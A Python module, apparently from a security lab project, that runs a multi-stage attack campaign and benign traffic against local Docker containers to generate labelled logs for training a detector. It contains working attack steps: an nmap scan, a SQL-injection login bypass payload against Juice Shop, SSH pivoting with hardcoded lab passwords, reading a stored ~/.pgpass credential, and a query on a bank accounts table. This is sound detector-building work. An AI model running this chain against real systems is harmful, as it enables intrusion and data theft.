"""Campaign runner: executes real, repeatable activity against the lab and writes
a labelled operation log for the detector (Phase 4) to learn from.

Every step runs from inside the network namespace of the host that would really
perform it, so the traffic crosses the zone router exactly as a genuine action
would. Each step is recorded with its MITRE ATT&CK technique, the hosts and port
involved, start/end timestamps, a short command summary (never a secret) and
whether it succeeded.

Two modes:
  attack  the multi-stage path the attack graph identified, from entry to the DB
  benign  ordinary cross-zone activity (browsing, an admin login, an app query),
          so the detector has negatives that look superficially similar

Target authorisation: the lab's own containers only. The lab has no route off the
host, so nothing here can touch anything but itself.
"""
from __future__ import annotations

import base64
import json
import time
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Callable, Dict, List, Optional

from . import docker

REDTEAM = "cyberlab/redteam"
OUT = Path(__file__).resolve().parent.parent / "lab" / "out"

# Lab-only credentials, matching lab/compose.yaml defaults. Overridable by env in
# the caller; these are deliberately weak and guard nothing real.
OPS_PW = "summer2024"
DB_APP_PW = "bankapp-lab"

TECH = {
    "T1046": "Network Service Discovery",
    "T1190": "Exploit Public-Facing Application",
    "T1078": "Valid Accounts",
    "T1552.001": "Unsecured Credentials: Credentials In Files",
    "T1005": "Data from Local System",
    "benign": "Benign activity",
}
SSH_OPTS = "-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5"


@dataclass
class Event:
    step: int
    label: str          # malicious | benign
    technique: str
    technique_name: str
    src: str            # host the action originates from
    dst: str            # host it targets
    dst_ip: str
    port: int
    action: str         # short human summary, no secrets
    started: str
    ended: str
    ok: bool
    detail: Dict = field(default_factory=dict)


class Campaign:
    def __init__(self, label: str, quiet: bool = False) -> None:
        hosts = {h.name: h for h in docker.lab_hosts()}
        if not hosts:
            raise SystemExit("no lab hosts running: docker compose -f lab/compose.yaml up -d --wait")
        self.h = hosts
        self.ip = {n: hh.ip for n, hh in hosts.items()}
        self.label = label
        self.quiet = quiet
        self.n = 0
        self.events: List[Event] = []

    def _record(self, technique: str, src: str, dst: str, port: int, action: str,
                run: Callable[[], docker.subprocess.CompletedProcess],
                detail_from: Optional[Callable] = None) -> bool:
        self.n += 1
        started = _now()
        try:
            res = run()
            ok = res.returncode == 0
            detail = detail_from(res) if detail_from else {}
        except docker.subprocess.TimeoutExpired:
            res, ok, detail = None, False, {"error": "timeout"}
        ev = Event(self.n, self.label, technique, TECH.get(technique, technique),
                   src, dst, self.ip.get(dst, ""), port, action, started, _now(), ok, detail)
        self.events.append(ev)
        if not self.quiet:
            flag = "ok " if ok else "FAIL"
            print(f"  [{flag}] step {self.n:<2} {technique:<10} {src} -> {dst}:{port}  {action}"
                  + (f"  {detail}" if detail else ""))
        time.sleep(1.0)  # spacing so the sensor timeline has resolution
        return ok

    # ---- individual steps run from the correct zone via the toolkit container ----
    def _ns(self, host: str, script: str, timeout: float = 120):
        return lambda: docker.sh_in_netns(host, script, image=REDTEAM, timeout=timeout)

    def recon(self) -> bool:
        dst = self.ip["lab-web"]
        return self._record("T1046", "lab-attacker", "lab-web", 3000,
                            "port scan of the web host",
                            self._ns("lab-attacker", f"nmap -n -Pn -T4 --top-ports 50 {dst} | tail -5"))

    def exploit_web(self) -> bool:
        # Canonical OWASP Juice Shop login auth-bypass: the standard training
        # exercise for this intentionally vulnerable app. A real HTTP request;
        # success = the response carries an authentication token.
        dst = self.ip["lab-web"]
        # base64 so the payload (which contains a quote) survives shell quoting intact
        payload = json.dumps({"email": "' OR true--", "password": "x"})
        b64 = base64.b64encode(payload.encode()).decode()
        script = (f"echo {b64} | base64 -d | "
                  f"curl -s -m 10 -H 'Content-Type: application/json' -d @- "
                  f"http://{dst}:3000/rest/user/login "
                  f"| jq -e '.authentication.token' >/dev/null && echo TOKEN")
        return self._record("T1190", "lab-attacker", "lab-web", 3000,
                            "web login exploit (auth bypass)",
                            self._ns("lab-attacker", script),
                            lambda r: {"foothold": "TOKEN" in r.stdout})

    def pivot_ssh(self) -> bool:
        # Valid-account login from the DMZ web host into the internal file server.
        dst = self.ip["lab-files"]
        script = f"sshpass -p '{OPS_PW}' ssh {SSH_OPTS} ops@{dst} 'id -un'"
        return self._record("T1078", "lab-web", "lab-files", 22,
                            "ssh login to the file server as ops",
                            self._ns("lab-web", script),
                            lambda r: {"shell_as": r.stdout.strip()})

    def loot_credential(self) -> bool:
        dst = self.ip["lab-files"]
        # Count the credential lines; never print the secret itself.
        script = (f"sshpass -p '{OPS_PW}' ssh {SSH_OPTS} ops@{dst} "
                  f"'wc -l < ~/.pgpass'")
        return self._record("T1552.001", "lab-web", "lab-files", 22,
                            "read stored DB credential from ~/.pgpass",
                            self._ns("lab-web", script),
                            lambda r: {"cred_lines": r.stdout.strip()})

    def exfil_db(self) -> bool:
        # From the internal zone, use the stolen credential to read the crown jewel.
        dst = self.ip["lab-db"]
        script = (f"PGPASSWORD='{DB_APP_PW}' psql -h {dst} -U bankapp -d bank -tAc "
                  f"'select count(*) from bank.accounts'")
        return self._record("T1005", "lab-files", "lab-db", 5432,
                            "read bank.accounts from the database",
                            self._ns("lab-files", script),
                            lambda r: {"rows_read": r.stdout.strip()})

    # ---------------------------------------------------------- benign background
    def benign_browse(self) -> bool:
        dst = self.ip["lab-web"]
        return self._record("benign", "lab-attacker", "lab-web", 3000, "browse the web shop home page",
                            self._ns("lab-attacker", f"curl -s -m 10 -o /dev/null -w '%{{http_code}}' http://{dst}:3000/"),
                            lambda r: {"http": r.stdout.strip()})

    def benign_admin(self) -> bool:
        dst = self.ip["lab-files"]
        return self._record("benign", "lab-web", "lab-files", 8080, "fetch a file from the internal share",
                            self._ns("lab-web", f"curl -s -m 10 -o /dev/null -w '%{{http_code}}' http://{dst}:8080/README.txt"),
                            lambda r: {"http": r.stdout.strip()})

    def benign_app_query(self) -> bool:
        dst = self.ip["lab-db"]
        script = (f"PGPASSWORD='{DB_APP_PW}' psql -h {dst} -U bankapp -d bank -tAc "
                  f"'select count(*) from bank.customers where id = 1'")
        return self._record("benign", "lab-files", "lab-db", 5432, "ordinary application query",
                            self._ns("lab-files", script),
                            lambda r: {"ok": r.stdout.strip()})

    def benign_admin_ssh(self) -> bool:
        # A legitimate admin SSH session, so port 22 is not attack-only and the
        # detector cannot win on the port alone.
        dst = self.ip["lab-files"]
        script = f"sshpass -p '{OPS_PW}' ssh {SSH_OPTS} ops@{dst} 'ls -la /srv/share'"
        return self._record("benign", "lab-web", "lab-files", 22, "routine admin ssh session",
                            self._ns("lab-web", script),
                            lambda r: {"ok": r.returncode == 0})

    def benign_db_report(self) -> bool:
        # A legitimate larger read, so a big result set is not attack-only either.
        dst = self.ip["lab-db"]
        script = (f"PGPASSWORD='{DB_APP_PW}' psql -h {dst} -U bankapp -d bank -tAc "
                  f"'select id, full_name, email from bank.customers order by id limit 300'")
        return self._record("benign", "lab-files", "lab-db", 5432, "scheduled reporting query",
                            self._ns("lab-files", script),
                            lambda r: {"ok": r.returncode == 0})

    # ------------------------------------------------------------------ orchestration
    def run_attack(self) -> bool:
        """Returns True only if the attacker actually read the bank data."""
        if not self.quiet:
            print(f"ATTACK campaign ({self.label})")
        self.recon()
        reached_db = False
        if self.exploit_web():
            if self.pivot_ssh():
                self.loot_credential()
                reached_db = self.exfil_db()
        return reached_db

    def run_benign(self, rounds: int = 4) -> None:
        if not self.quiet:
            print(f"BENIGN campaign ({self.label}), {rounds} rounds")
        for _ in range(rounds):
            self.benign_browse()
            self.benign_admin()
            self.benign_admin_ssh()
            self.benign_app_query()
            self.benign_db_report()

    def save(self, kind: str) -> Path:
        OUT.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
        log = OUT / f"campaign_{kind}_{stamp}.jsonl"
        with log.open("w") as f:
            for e in self.events:
                f.write(json.dumps(asdict(e)) + "\n")
        # also keep a stable "latest" pointer per kind for the detector
        (OUT / f"campaign_{kind}_latest.jsonl").write_text(log.read_text())
        return log


def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def run(mode: str, quiet: bool = False) -> dict:
    c = Campaign(label=mode, quiet=quiet)
    reached_db = False
    if mode == "attack":
        reached_db = c.run_attack()
    elif mode == "benign":
        c.run_benign()
    else:
        raise SystemExit(f"unknown mode: {mode}")
    log = c.save(mode)
    ok = sum(1 for e in c.events if e.ok)
    if not quiet:
        print(f"\n{len(c.events)} steps, {ok} succeeded -> {log}")
    return {"mode": mode, "reached_db": reached_db, "steps": len(c.events),
            "ok": ok, "log": str(log)}
